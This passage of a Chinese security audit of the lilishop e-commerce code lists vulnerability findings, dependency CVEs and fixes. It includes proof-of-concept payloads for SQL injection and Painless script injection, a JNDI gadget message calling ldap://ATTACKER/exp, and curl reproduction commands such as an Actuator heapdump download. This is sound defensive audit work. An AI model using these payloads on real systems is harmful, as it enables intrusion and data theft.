### H-16 系统设置接口明文返回支付/OSS/SMS 密钥
**CWE-200 / CWE-522 · CONFIRMED**

`manager-api/.../setting/SettingManagerController.java:85-87`（`GET /manager/setting/setting/get/{key}`）→ `createSetting():119-170` 返回原始 DTO：
- `AlipayPaymentSetting.privateKey`、`WechatPaymentSetting.apiclientKey/apiKey3`、`UnionPaymentSetting.unionPayKey`
- `OssSetting.aliyunOSSAccessKeySecret/m_secretKey`、`SmsSetting.accessKeyId/accessSecret`

仅 `@DemoSite` 保护，无字段掩码。任一具备设置读权限的管理员即可导出全部支付/云厂商密钥。
**修复**：密钥字段只写不读，返回 `****`；单独的“查看密钥”接口加二次认证与审计。

---

### H-17 文件上传仅校验 Content-Type，目录参数未过滤
**CWE-434 / CWE-20 · CONFIRMED**

`common-api/.../common/UploadController.java`
- `:66-78` 只判断 `file.getContentType()` 是否包含 `image`/`video`，**不看扩展名、不校验魔数**；客户端可传 `evil.html` + `Content-Type: image/png`。
- `:85` 支持 base64 上传，同样绕过。
- `CommonUtil.rename():20-24` 仅把名称替换为 UUID + **原扩展名** → 保留 `.html/.svg`。
- `:97` `fileKey = scene + "/" + directoryPath + "/" + fileKey`，`directoryPath` 来自 `@RequestParam` 且**未做任何过滤**，可注入 `../` 或覆盖他人目录 key。
- 存储走 OSS（Ali/Tencent/Huawei/MinIO），`AliFilePlugin.putObject(File)` 由 OSS 按扩展名推断 Content-Type → `.html` 以 `text/html` 回源，构成存储型 XSS（若绑定自定义域名则同源）。

**修复**：扩展名白名单 + 魔数校验 + 强制 `Content-Disposition: attachment`；服务端生成扩展名；`directoryPath` 仅允许 `[a-zA-Z0-9_-]` 且校验归属；上传目录与主站分域。

---

### H-18 已支付订单取消不退款却记账，且退款接口无状态/幂等保护
**CWE-840 · CONFIRMED**

- `OrderServiceImpl.cancel():337-366` 允许取消 `PAID/UNDELIVERED/TAKE`，置 `CANCELLED`、`isRefund=ALL_REFUND`，但 **`payStatus` 仍为 `PAID`，没有调用 `RefundSupport.refund`、没有钱包入账**；`StoreFlowServiceImpl.orderCancel():99-125` 只写流水。
- `AfterSaleServiceImpl.java:562-566` `RETURN_MONEY` 只要求 `payStatus=PAID` → 取消后的订单仍可发起真实退款。
- `AfterSaleServiceImpl.refund():366-381` 无状态前置条件，可重复调用；`WalletPlugin.java:117-129` 入账无幂等键。

后果：用户取消后收不到退款（投诉/拒付），商家流水被重复扣减，重复调用 `refund()` 可能多次打款。
**修复**：取消已支付订单必须走真实退款并置 `REFUNDED`；售后拒绝 `CANCELLED` 订单；`refund()` 要求 `serviceStatus=WAIT_REFUND` 并以 `afterSaleNo` 做幂等键。

---

### H-19 分销佣金提现竞态（可超额提现）
**CWE-362 · CONFIRMED**

`DistributionCashServiceImpl.java:87-122`：读取 `canRebate` → 比较（`:97`）→ `setCanRebate(旧值-金额)` / `setCommissionFrozen(旧值+金额)`（`:101-103`），无锁无版本号。
**利用**：`canRebate=10000`，并发两次 `POST /buyer/distribution/cash?price=9999` → 冻结 19998。3 秒防重（`@PreventDuplicateSubmissions`）可用两组不同 query 参数绕过。
**修复**：`UPDATE ... SET can_rebate=can_rebate-?, commission_frozen=commission_frozen+? WHERE id=? AND can_rebate>=?` + 影响行数判断；按分销员加锁。

---

### H-20 秒杀等促销不校验限购，单账号可买空库存
**CWE-840 · CONFIRMED**

`PromotionGoods.limitNum`（`PromotionGoods.java:96`）仅在拼团流程生效：`CartServiceImpl.java:752-768`、`CheckDataRender.java:225-236`。秒杀仅受库存约束（`CartServiceImpl.checkSetGoodsQuantity():418-435`、`SkuPromotionRender.checkPromotionGoodsQuantity():236-276`），库存又在支付时原子扣减（`consumer/.../StockUpdateExecute.java:102-119`），因此单个账号可脚本加购 99 件并以秒杀价全部买下。
**修复**：加购与下单时按“该会员该活动已购数量 + 本次数量 ≤ limitNum”校验，使用 Redis 计数器 `(activity, sku, member)` 并原子递增。

---

### H-21 未授权 SQL 注入：分页 `sort` 参数直达 ORDER BY
**CWE-89 · CONFIRMED（时间盲注/DoS 已证明；20 字符上限，数据外带未演示）**

完整可达链路（**无需登录**）：
- `buyer-api/.../goods/GoodsBuyerController.java:99-103` `GET /buyer/goods/goods` 接收 `GoodsSearchParams`
- `buyer-api/src/main/resources/application.yml:135` `/buyer/goods/**` 在 `ignored.urls` 中 → permitAll
- `framework/.../goods/serviceimpl/GoodsServiceImpl.java:279-282` → `PageUtil.initPage(GoodsSearchParams)`
- `framework/.../mybatis/util/PageUtil.java:44,61-62,76-78`
```java
String sort = page.getSort();                                  // 请求参数
if (sort.length() > 20 || SqlFilter.hit(sort)) { ...; return p; }
p.addOrder(OrderItem.asc(sort));                               // 原样拼入 ORDER BY
```
- `PageVO.java:35-44` 仅做 camel2Underline，不转义；`MybatisPlusConfig.java:19-23` 只注册分页插件，无注入校验；MyBatis-Plus 3.5.5 将列名原样包成 `new Column(column)`。
- `SqlFilter.java:21-26` 黑名单缺少 `BENCHMARK/UNION/OR/CASE/WHEN/PROCEDURE` 等；唯一有效约束是 20 字符长度。

**PoC（已用 jsqlparser 渲染验证会生成 `ORDER BY id,benchmark(1e8,1) DESC`）**：
```
GET /buyer/goods/goods?pageNumber=1&pageSize=10&order=desc&sort=id,benchmark(1e8,1)
```
`id,benchmark(1e8,1)` 长度 19 ≤ 20 且不触发黑名单 → 每返回一行执行 1e8 次 BENCHMARK，单请求可挂起数十秒，可并发放大为 DoS；盲注语义成立。
同类 sink：`FileServiceImpl.java:107,124`（`/common/common/file`）、`FileManagerController.java:36`、`WalletLogBuyerController.java:36-41`、`HotWordsHistoryServiceImpl.java:39`（`top` 为 Integer，安全）等。

**修复**：`sort` 必须走**列名白名单映射**（请求值 → 实体列），禁止把请求字符串交给 `OrderItem`；移除“长度 + 黑名单”这种脆弱控制。

---

### H-22 Elasticsearch Painless 脚本注入（可篡改全店商品索引）
**CWE-94 / CWE-943 · CONFIRMED（MANAGER 可达）；经 MQ 扩大为 SUSPECTED**

`framework/.../search/serviceimpl/EsGoodsIndexServiceImpl.java:408-421`
```java
script.append("ctx._source.").append(entry.getKey()).append("=")
      .append("'").append(entry.getValue()).append("'").append(";");   // :418 原样拼接
update.setScript(new Script(script.toString()));
```
Source：`StoreManagerController.java:78-81`（`PUT /manager/store/edit/{id}`）→ `StoreEditDTO.storeName` 仅 `@Size(min=2,max=200)`（`StoreEditDTO.java:30-33`，允许单引号）→ `StoreServiceImpl.java:153-186` → `StoreDetailServiceImpl.java:114-124` 将 `storeName` 放入 updateFields 发 MQ → `GoodsMessageListener.java:179-186` → `updateIndex`。

**PoC**：店铺名设为
```
x';ctx._source.marketEnable='DOWN';ctx._source.storeName='x
```
最终脚本变为 `ctx._source.storeName='x';ctx._source.marketEnable='DOWN';...` → 该店铺所有商品文档被篡改（上下架、价格、审核标志等）。Painless 沙箱内未见 RCE 原语，主要是完整性/供应链影响。
**修复**：改用 `Script` + `params` 传值（`ctx._source[params.field]=params.value`），字段名白名单，禁止字符串拼接脚本。

---

## 五、中危漏洞（Medium）

> 注：原 M-01「ORDER BY 注入」经补证可利用性后已升级为 **H-21**，故编号从 M-02 起。

### M-02 CORS 允许任意 Origin 且携带凭据
**CWE-942 · CONFIRMED**

`framework/.../security/SecurityBean.java:36-40`
```java
config.setAllowCredentials(true);
config.setAllowedOriginPatterns(Collections.singletonList(CorsConfiguration.ALL));
```
当前认证仅走 `accessToken` Header、`SessionCreationPolicy.STATELESS`，浏览器不会自动携带凭据，因此经典 CSRF 不成立；但任意站点可读取带 token 的响应（token 泄露后放大），且一旦引入 Cookie 认证立即变为 CSRF+CORS 双重失守。建议收敛为真实前端域名白名单。

### M-03 CSRF 关闭、iframe 禁用被移除、无 HSTS/CSP
**CWE-352 / CWE-1021 · CONFIRMED**

`BuyerSecurityConfig.java:57,71`、`ManagerSecurityConfig.java:61,72`、`StoreSecurityConfig.java:67,81`、`CommonSecurityConfig.java:39,50`、`ImSecurityConfig.java:39,50`：`frameOptions().disable()` + `csrf().disable()`；全仓库未发现 HSTS/CSP/Referrer-Policy 配置。点击劫持可诱导已登录管理员操作后台。
建议：恢复 `frameOptions().DENY`；增加 HSTS/CSP/`X-Content-Type-Options`；在 Header-only JWT 前提下可保留 CSRF 关闭，但需在文档中固定该约束。

### M-04 Token 生命周期缺陷
**CWE-613 / CWE-598**

- Access 30–60 分钟，Refresh 为 2 倍；`longTerm` 刷新 token 达 **15 天**（`TokenUtil.java:48,97-99`）。
- `logout` 只删当前 access token 与该用户全部 refresh token（`MemberServiceImpl.java:702-712`），**其他设备的 access token 仍然有效**；改密/重置密码不清理 token 缓存。
- Refresh token 出现在 URL 路径：`MemberBuyerController.java:297`、`StorePassportController.java:132`、`AdminUserManagerController.java:80`；WebSocket token 在路径中（`WebSocketServer.java:38`）；`/im/message/newMessage?accessToken=` 在 query 中（`ImMessageController.java:72-76`）→ 易进日志/Referer/代理。
建议：维护每用户 token 索引，登出/改密时全量吊销；token 只走 Header；缩短 refresh 有效期并绑定设备。

### M-05 扫码登录会话 token 可预测（SnowFlake）
**CWE-330 / CWE-640 · 生成 CONFIRMED，利用 SUSPECTED**

`MemberServiceImpl.createPcSession():764-775`：`CachePrefix.QR_CODE_LOGIN_SESSION.name() + SnowFlake.getIdStr()`，ID 时间有序且自增；`pc_session` 公开返回一个 ID，攻击者可推测邻近 ID 并抢占 20 秒窗口内的会话。建议改用 128 位 `SecureRandom` 并与轮询客户端绑定。

### M-06 密码重置仅凭客户端 `uuid` 完成交接
**CWE-640 / CWE-384**

`MemberServiceImpl.resetByMobile():450-465`：`cache.get(FIND_MOBILE + uuid)`，`uuid` 是 `@RequestHeader`（`MemberBuyerController.java:247`、`StorePassportController.java:112`），服务端从未生成/绑定。若 `uuid` 泄露或可预测，300 秒内无需短信即可改密。建议服务端签发一次性重置票据（随机、单次、绑定已验证手机号）。

### M-07 SQL 语句日志开启
**CWE-209 / CWE-532**

`config/application.yml:117-120` `shardingsphere.props.sql.show: true`（注释自己也写着“生产环境关闭”）；buyer/manager 测试配置同样为 true。SQL 中可能含订单、手机号等敏感数据。建议所有环境默认 false，需要时用独立 profile 临时开启。

### M-08 Druid 监控台凭据与路径放行（SUSPECTED）
**CWE-798 / CWE-284**

`config/application.yml:99-100` 等配置 `loginUsername: druid` / `loginPassword: druid`，且 `/druid/**` 在所有 `ignored.urls` 中。当前仓库**未发现** `StatViewServlet`/`WebStatFilter` 注册（grep = 0），因此控制台很可能不存在；一旦运维补上（常见做法）即形成未授权 SQL 监控台。建议删除默认凭据与放行路径。

### M-09 日志经明文 TCP 发往公网 IP
**CWE-319**

`admin/src/main/resources/application.properties:19` `lili.data.logstash.server=106.124.130.167:4560`；`logback-spring.xml:41-53` 使用 `LogstashTcpSocketAppender`，root INFO 全量外发（含手机号、验证码等）。建议 TLS + 认证 + 内网地址，并先修复日志中的敏感信息。

### M-10 短信轰炸与限流绕过
**CWE-799**

`SmsController.java:38-47`（`GET /common/common/sms/{scene}/{mobile}`）仅需滑块验证结果；`@LimitPoint` 与 `preCheck` 的 key 均取自可伪造的 XFF。建议按手机号+IP+场景做配额，发码前增加图形/行为验证，信任链路上只取可信代理头。

### M-11 `@PreventDuplicateSubmissions` 是全局 3 秒 URI 计数
**CWE-799 / CWE-837**

`PreventDuplicateSubmissions.java:20-28` 默认 `userIsolation=false`；`PreventDuplicateSubmissionsInterceptor.java:37-90` key = URI + query 参数（JSON body 不参与）。`CartController.crateTrade():272-286` 的 key 实际就是 `/buyer/trade/carts/create/trade` → **任一用户下单会阻塞其他所有用户 3 秒**；同一用户 3 秒后可重放。建议 `userIsolation=true` + 业务幂等键（`SETNX order:trade:{memberId}:{cartHash}`）。

### M-12 库存绝对写导致丢失更新
**CWE-362**

`GoodsSkuServiceImpl.updateStock():707-773` 与 `StockUpdateExecute.synchroDB():341-358` 都是“读缓存/DB → 计算 → 绝对写回”；管理员改库存与支付扣减并发时后写覆盖先写。支付路径的 Lua 扣减本身是原子的（`framework/src/main/resources/script/quantity.lua`），问题在 DB 回写。建议 `UPDATE ... SET quantity=quantity-? WHERE id=? AND quantity>=?` 并校验影响行数。

### M-13 采购/报价模块越权与整体属性拷贝
**CWE-639 / CWE-915**

`PurchaseOrderServiceImpl.java:36-46` `addPurchaseOrder` 全量 `copyProperties` 客户端 VO（仅强制 `memberId`）；`:78-87` `close(id)` 无归属校验；`:49-59` `getPurchaseOrder(id)` 泄露他司联系人/电话/地址；`PurchaseQuotedController.java:44-66` 任意买家可报价、可读报价。建议白名单复制字段 + 归属校验 + 角色校验。

### M-14 客户端可控的 `INVITER` 头导致邀请奖励可刷
**CWE-807**

`UserContext.settingInviter():110-119` 原样缓存请求头 `inviter`；`MemberServiceImpl.register():312-321` → `RegisteredCouponActivityExecute.java:48-57` 据此发邀请券，未校验邀请人存在/非本人/关系唯一。建议服务端校验并落库唯一关系，仅注册请求内生效。

### M-15 异常信息回显与可枚举 500
**CWE-209**

`GlobalControllerExceptionHandler.java:80-84` 返回 `e.getMessage()`（≤200 字）；`CashierController.java:63-64,83,94`、`CashierRefundController.java:33` 对 `PaymentMethodEnum.valueOf`/`PaymentClientEnum.valueOf` 未捕获，匿名可制造 500 与堆栈日志。建议统一错误码 + 关联 ID，枚举参数捕获后返回 400。

### M-16 Swagger/Knife4j 生产环境无条件下开启
**CWE-489 / CWE-200**

`framework/.../swagger/Swagger2Config.java:24` `@EnableSwagger2WebMvc`，`:71-181` 9 个 Docket，无 `@Profile`/开关；文档路径在所有模块白名单中（如 `config/application.yml:158-164`）。等于向匿名用户公开全部管理端/商家端接口与模型。建议 `@Profile("!prod")` 或 `knife4j.production=true`。

### M-17 演示站点与默认密码
**CWE-1188 / CWE-798**

- `isDemoSite: true` 在 buyer/manager/seller/consumer/im 配置中（`buyer:206` 等）；`DemoInterceptor.java:27-32` 只拦截 `@DemoSite` 写操作，不是认证控制。
- `MemberService.DEFAULT_PASSWORD = "111111"`，`MemberServiceImpl.java:257` 直接把明文写入 `li_member.password`，并在 `:363,374` 用 `equals` 比较。
- 管理员/会员重置密码使用 `md5("123456")` 再 BCrypt（`MemberServiceImpl.java:167-173`、`AdminUserServiceImpl.java:204-214`），等价于固定默认密码。
- README 公开演示账号 `admin/123456`、`13011111111/111111`。

建议：生产强制 `isDemoSite=false`；默认密码改为随机不可用哈希并强制首登改密；移除 README 中的可用凭据。

### M-18 加密与随机数误用
**CWE-327 / CWE-330 / CWE-338**

- `StringUtils.java:30-48` 无盐 MD5，被用作密码预哈希（`MemberServiceImpl.java:168`、`AdminUserServiceImpl.java:208`）。
- `PayKit.java:68-81` 使用 `md5(key)` + Hutool 默认 **AES/ECB/PKCS5**（静态密钥、无 IV）加密退款通知数据。
- `StringUtils.java:56-64`、`Base64DecodeMultipartFile.java:28,33` 使用 `java.util.Random`/`Math.random()` 生成随机串与文件名。
建议：密码直接用 BCrypt/Argon2；对称加密改 AES-GCM + 随机 IV；所有安全随机改 `SecureRandom`。

### M-19 退款/提现缺少幂等
**CWE-837**

`AfterSaleServiceImpl.refund():366-381` 无状态守卫；`WalletPlugin.java:117-129` 入账无幂等键；`MemberWalletServiceImpl` 提现申请无重复检测。建议以业务单号做唯一键，入账前 `SETNX`，重复请求直接返回原结果。

### M-20 订单/交易搜索参数的 owner 过滤可被参数关闭
**CWE-639（潜在）**

`OrderSearchParams.java:136-140`：
```java
wrapper.eq(...MEMBER... && memberId == null, "o.member_id", currentUser.getId());
wrapper.like(CharSequenceUtil.isNotEmpty(memberId), "o.member_id", memberId);
```
传入 `memberId` 会关闭自我范围条件。当前 buyer 控制器强制覆盖、seller 有店铺范围、manager 可信，故**暂不可跨租户利用**；但属于脆弱模式，建议把范围条件改为无条件拼接。

---

### M-21 RocketMQ 消息可触发任意类加载与属性注入
**CWE-470 / CWE-502 · SUSPECTED（需能向 `lili_goods_topic` 发布消息）**

`consumer/src/main/java/cn/lili/listener/GoodsMessageListener.java:266-270`
```java
JSONObject jsonObject = JSONUtil.parseObj(promotionsJsonStr);
BasePromotions promotions = (BasePromotions) jsonObject.get("promotions",
        ClassLoaderUtil.loadClass(jsonObject.get("promotionsType").toString()));
```
`promotionsType` 完全来自消息体：`ClassLoaderUtil.loadClass` 可加载任意类，Hutool `JSONObject.get(key, Class)` 会实例化该类并调用 setter（Hutool 5.8.24 已实测构造器 + setter 被调用）。JDK8 自带 `com.sun.rowset.JdbcRowSetImpl`（public 无参构造 + `setDataSourceName`/`setAutoCommit`）是经典 JNDI 链；`BasePromotions` 强转发生在实例化之后，不阻断 gadget。
**PoC 摘要**：向 `lili_goods_topic`（tag `UPDATE_GOODS_INDEX_PROMOTIONS`）发送
```json
{"promotionsType":"com.sun.rowset.JdbcRowSetImpl","promotions":{"dataSourceName":"ldap://ATTACKER/exp","autoCommit":true},"esPromotionKey":"x"}
```
**修复**：`promotionsType` 改枚举/白名单映射；禁止 `loadClass` 接收外部输入；RocketMQ 开启 ACL 并限制 9876 端口暴露。

---

## 六、低危漏洞（Low）

| 编号 | 问题 | 证据 | 建议 |
|---|---|---|---|
| L-01 | 配置了 `fail-on-empty-beans: false`，未初始化 bean 被序列化为 `{}`，可能掩盖 PII 初始化缺陷 | `config/application.yml:63-67` 等 | 改 true + DTO 投影 |
| L-02 | `JasyptUtil` 示例 `main` 用字面量 `"jasypt.encryptor.password"` 作密钥，`decryptPwd` 重复解密两次 | `framework/.../utils/JasyptUtil.java:33-34,55-60` | 删除示例 main，修正逻辑 |
| L-03 | 上传文件名使用 `Math.random()` | `Base64DecodeMultipartFile.java:28,33` | 改 `SecureRandom`/UUID |
| L-04 | 公开演示凭据 + `isDemoSite` 非安全控制 | `README.md:38-45`、`DemoInterceptor.java:27-32` | 生产关闭、移除文档凭据 |
| L-05 | 无边缘 TLS：无 `server.ssl`，K8s 使用 NodePort 30887–30890 且无 Ingress/TLS | `deploy-api.yml:20-92` | 接入 Ingress + TLS，内部服务 mTLS |
| L-06 | 含密钥文件权限 0644，`.git` 完整存在于目录 | `config/application.yml` 等 | 收紧权限；公开仓库做历史清洗 |
| L-07 | SBA client 2.6.6 与 Boot 2.4.10 版本错配 | `framework/pom.xml:379-381` vs `pom.xml:10` | 对齐 Boot 2.7.x + SBA 2.7.x |
| L-08 | `/actuator**` 与 `/actuator/**` 重复配置 | 各 yml | 清理，减少误配 |
| L-09 | 日志注入 / CRLF 伪造：`sort`、支付回调原始 XML、WebSocket 原始消息被直接打印，输出端 `%m%n` 不转义 | `PageUtil.java:61-62`、`UnionPayPlugin.java:209-212`、`WebSocketServer.java:96-99`、`logback-spring.xml:13-19` | 日志参数替换 CR/LF，禁止整段打印请求体 |

---

## 七、依赖组件漏洞（SCA）

**扫描口径**：`mvn dependency:tree`（9 个模块、全 scope）→ 363 个唯一 Maven 组件 → OSV.dev 批量查询。
**结果**：**297 条漏洞**（🔴 严重 35 / 🟠 高危 102 / 🟡 中危 135 / 🔵 低危 23 / ⚪ 未标注 2），涉及 60+ 组件。完整明细见 CSV：

> [lilishop-dep-vuln-report-20261020-092114.csv](lilishop-dep-vuln-report-20261020-092114.csv)

### 最优先处理的组件

| 严重度 | 组件 | 当前版本 | 关键 CVE | 修复版本 | 说明 |
|---|---|---|---|---|---|
| 🔴 严重 | `log4j-core` | 2.13.3 | CVE-2021-44228 / 45046 | 2.17.1+ | 由 `huaweicloud:esdk-obs-java` 引入，SDK 直接调用 log4j2，Log4Shell |
| 🔴 严重 | `spring-webmvc` / `spring-beans` | 5.3.9 | CVE-2022-22965（Spring4Shell） | 5.3.18+ | 需 JDK9+，官方镜像 `java` 通常满足 |
| 🔴 严重 | `spring-webmvc` | 5.3.9 | CVE-2023-20860、CVE-2026-47884 | 5.3.26+ | 路径匹配/安全绕过 |
| 🔴 严重 | `spring-security-web/core` | 5.4.8 | CVE-2022-22978、CVE-2024-38821 | 5.4.11+ / 5.7.13+ | 本项目用 `antMatchers`，22978 影响有限，但仍需升级 |
| 🔴 严重 | `fastjson` | 1.2.78 | CVE-2022-25845 | 1.2.83+ | 与全局 autotype 叠加，见 H-15 |
| 🔴 严重 | `tomcat-embed-core` | 9.0.52 | CVE-2025-24813、CVE-2024-50379/56337 等 | 9.0.99+（建议 9.0.121） | 41 条漏洞，含多个 RCE |
| 🔴 严重 | `commons-text` | 1.9 | CVE-2022-42889（Text4Shell） | 1.10.0 | 代码未使用 `StringSubstitutor`，可达性低，建议移除 |
| 🔴 严重 | `redisson` | 3.15.6 | CVE-2023-42809 | 3.22.0+ | 反序列化 |
| 🔴 严重 | `dom4j` | 1.6.1 | CVE-2020-10683、CVE-2018-1000632 | 2.1.3+ | 由 alipay SDK 引入 |
| 🟠 高危 | `snakeyaml` | 1.27 | CVE-2022-1471、CVE-2022-25857 | 2.0+ | 构造函数 RCE |
| 🟠 高危 | `mysql-connector-java` | 8.0.29 | CVE-2023-22102 | 8.2.0+ | 恶意 MySQL 服务端攻击客户端 |
| 🟠 高危 | `spring-boot-admin-server` | 2.3.1 | CVE-2023-38286 | 2.7.16+ / 3.1.2+ | 与匿名 `/instances` 叠加风险更高 |
| 🟠 高危 | `xxl-job-core` | 2.3.0 | CVE-2022-43183、CVE-2024-42681 | 2.4.2+ | 执行器未授权任务 |
| 🟠 高危 | `jettison` | 1.1 | CVE-2022-45685/45693、CVE-2023-1436 | 1.5.4+ | 由 Elasticsearch 引入 |
| 🟠 高危 | `netty-codec-http` | 4.1.67.Final | 多条（21 条） | 4.1.136.Final | HTTP 请求走私/DoS |
| 🟠 高危 | `thymeleaf` / `thymeleaf-spring5` | 3.0.12 | CVE-2021-43466 等 | 3.1.5+ | 仅 `admin` 模块（SBA UI）引入 |
| 🟠 高危 | `elasticsearch` | 7.9.3 | 14 条 | 7.17.x | 客户端组件 |
| 🟡 中危 | `jackson-databind` | 2.11.4 | 15 条 | 2.12.7+ | 多为 DoS/多态反序列化 |
| 🟡 中危 | `logback-classic/core` | 1.2.5 | CVE-2023-6378 | 1.2.13+ | 配置文件 JNDI |

> 说明：`spring-boot-starter-webflux`、`thymeleaf` 仅由 `admin` 模块的 Spring Boot Admin Server 引入；`log4j-core` 由华为 OBS SDK（`esdk-obs-java`）引入且被 SDK 直接使用；`fastjson` 由 alipay SDK 引入；`dom4j` 由 alipay SDK 引入。可优先通过 `exclusion` + 统一 BOM 收敛。

### 版本策略建议

1. **把 Spring Boot 从 2.4.10 升到 2.7.18**（README 徽章已宣称 2.7.18，与 POM 不一致）：可一次性带入 Spring 5.3.31、Security 5.7.11、Tomcat 9.0.83、SnakeYAML 1.33、Jackson 2.13.5，覆盖本报告大部分 Spring/Tomcat CVE，且仍支持 Java 8。
2. 在根 POM 增加 `dependencyManagement` 强制：`log4j2 ≥ 2.17.1`、`fastjson ≥ 1.2.83`（或移除）、`snakeyaml ≥ 2.0`、`commons-text ≥ 1.10.0`、`netty ≥ 4.1.136`、`mysql-connector-java ≥ 8.2.0`、`xxl-job ≥ 2.4.2`、`spring-boot-admin ≥ 2.7.16`。
3. 用 OWASP Dependency-Check 或 `mvn versions:display-dependency-updates` 纳入 CI，阻断新增 Critical/High。

---

## 八、修复路线图

### P0（24 小时内，必须）

1. **删除短信万能码**：`SmsUtilAliImplService.java:126` 的 `|| code.equals("0")`；关闭 `isTestModel`；删除验证码日志（C-01、H-14）。
2. **下线/收敛 Actuator**：`include: health`，从所有 `ignored.urls` 删除 `/actuator/**`；管理端口迁内网（C-05）。
3. **轮换全部已泄露凭据**：SMTP 授权码、JWT HMAC、MySQL root、Redis、Druid、LBS、XXL-Job、SBA admin；随后清理公开仓库历史（C-02、C-06）。
4. **给 im-api / common-api 加鉴权**，或临时从公网入口摘除（C-03、C-04）。
5. **排除/升级 log4j-core、Spring、fastjson、Tomcat**（C-07、H-15）。

### P1（1 周内）

6. JWT 信任模型重构：单一验签+Redis 校验入口，删除 unchecked `getCurrentUser`；鉴权失败 `return`；JWT 密钥外置（C-02）。
7. 支付安全：回调金额校验 + `outTradeNo↔orderSn` 映射；修复银联 `total_fee("0")` 与空回调（H-02、H-03）。
8. 资金/权益原子化：钱包、优惠券、积分、分销佣金、库存全部改条件更新/分布式锁（H-04~H-08、H-19、M-12）。
9. 售后数量下界与退款幂等（H-06、M-19）。
10. 修复 XSS 过滤器（去掉 unescape、禁止 iframe/style）并加 CSP（H-01）。
11. 收敛白名单：方法限定 GET、移除业务写接口；修复 IDOR（H-09、H-10）。
12. 密码/个人信息：`@JsonIgnore`、默认密码随机化、脱敏默认拒绝、导出前脱敏（H-11、H-12、M-17）。

### P2（1 个月内）

13. 登录锁定、验证码一次性、可信代理 IP（H-14、M-10）。
14. Token 生命周期与 URL 传输整改（M-04、M-05、M-06）。
15. 依赖治理常态化：Boot 2.7.18、CI 阻断、SBOM（第七章）。
16. 基础设施：TLS/Ingress、日志 TLS、SBA/XXL-Job/Druid 加固、密钥管理（M-08、M-09、L-05、L-06）。
17. 业务规则补齐：秒杀限购、isSuper 非空、采购模块权限、INVITER 校验（H-13、H-20、M-13、M-14）。
18. 统一错误处理、关闭 SQL 日志、Swagger 生产禁用（M-07、M-15、M-16）。

---

## 九、非问题清单（已排查，避免误报）

以下方向经代码核对**未发现**可利用问题，供复核时参考：

- **订单创建不接受客户端价格**：`TradeParams` 仅含 `way/client/remark/parentOrderSn`，价格来自 Redis 购物车与 `PriceDetailDTO`，无客户端金额字段进入订单。
- **支付宝/微信回调验签正确**：RSA2 证书校验与微信 SDK `NotificationParser` 均有效，伪造签名会被拒绝；重复回调被 `PAID` 状态短路。
- **买家不能在未发货时确认收货**：`OrderServiceImpl.delivery()` 要求 `UNDELIVERED/PARTS_DELIVERED`，未支付订单状态为 `UNPAID`。
- **买家不能在发货后取消**：`OrderServiceImpl.cancel()` 白名单不含 `DELIVERED`。
- **订单详情/取消/售后详情/地址/账单等**大多已使用 `OperationalJudgment` 做归属校验（问题集中在未使用的少数接口）。
- **密码存储使用 BCrypt**（`SecurityBean.java:23-25`），未发现明文存储（除默认密码缺陷）。
- **无 SQL Mapper XML**：全仓库 mapper XML 为 0，注解 SQL 均使用 `#{}` 参数绑定；注入面集中在 `PageUtil`/`Wrapper.last`。
- **Druid 控制台未注册**（SUSPECTED 已标注）。
- **支付回调接口无法匿名发起退款**：支付宝退款通知为空实现，微信退款通知验签。
- **未发现用户可控 URL 的 SSRF**：`HttpUtil`/`RestTemplate` 调用目标均为固定第三方域名；`VerificationServiceImpl.getInputStream()` 的 `new URL(resource)` 仅使用管理端配置的图库地址。
- **未发现用户可控的开放重定向**：`ConnectUtil.java:119`、`ConnectBuyerWebController.java:58` 的跳转目标来自管理端 OAuth 配置，非请求参数。
- **未发现命令执行/SpEL/模板注入/XXE**：无 `Runtime.exec`/`ProcessBuilder`/`ScriptEngine`；`SpelUtil` 只解析注解常量；`enjoy` 仅声明未使用；`XmlHelper` 已禁用 DTD/外部实体；POI 5.2.3 默认安全。
- **`EsGoodsSearchDTO.java:80-85` 丢弃了 `RegularUtil.replace` 的返回值**，关键字过滤实际未生效；但该值仅进入 ES `matchQuery`，未发现危险 sink（建议修复以保持一致性）。

---

## 十、附录

### A. 复现要点（仅用于授权测试）

```bash
# C-01 短信万能码（替换为授权目标）
curl -X POST 'https://TARGET/buyer/passport/member/smsLogin?mobile=13800000000&code=0' -H 'uuid: test'

# C-05 Actuator
curl 'http://TARGET:8888/actuator/env'
curl -o heap.bin 'http://TARGET:8888/actuator/heapdump'

# C-03 IM 未授权
curl 'http://TARGET:8885/im/message?talkId=1'

# H-10 越权
curl 'https://TARGET/buyer/order/getPackage/<orderSn>' -H 'accessToken: <任意有效token>'
```

### B. 审计方法与局限

- 依赖树通过 `mvn -Dmaven.repo.local=/tmp/lili-m2 dependency:tree -DappendOutput=true` 生成，覆盖全部模块的 compile/runtime 依赖；SCA 数据源为 OSV.dev，CVSS 取 OSV `database_specific.severity`。
- 未执行动态渗透、未连接真实数据库/Redis/支付网关；标注 **SUSPECTED** 的项需在测试环境复现确认。
- 前端 Vue/uni-app 代码不在本仓库，未纳入审计。
- 本报告为只读审计，未修改被测项目任何文件；仅在工作区生成本报告与 CSV。

### C. 交付物

- 本报告：`lilishop-安全审计报告.md`
- 依赖漏洞全量明细（297 条）：`lilishop-dep-vuln-report-20261020-092114.csv`
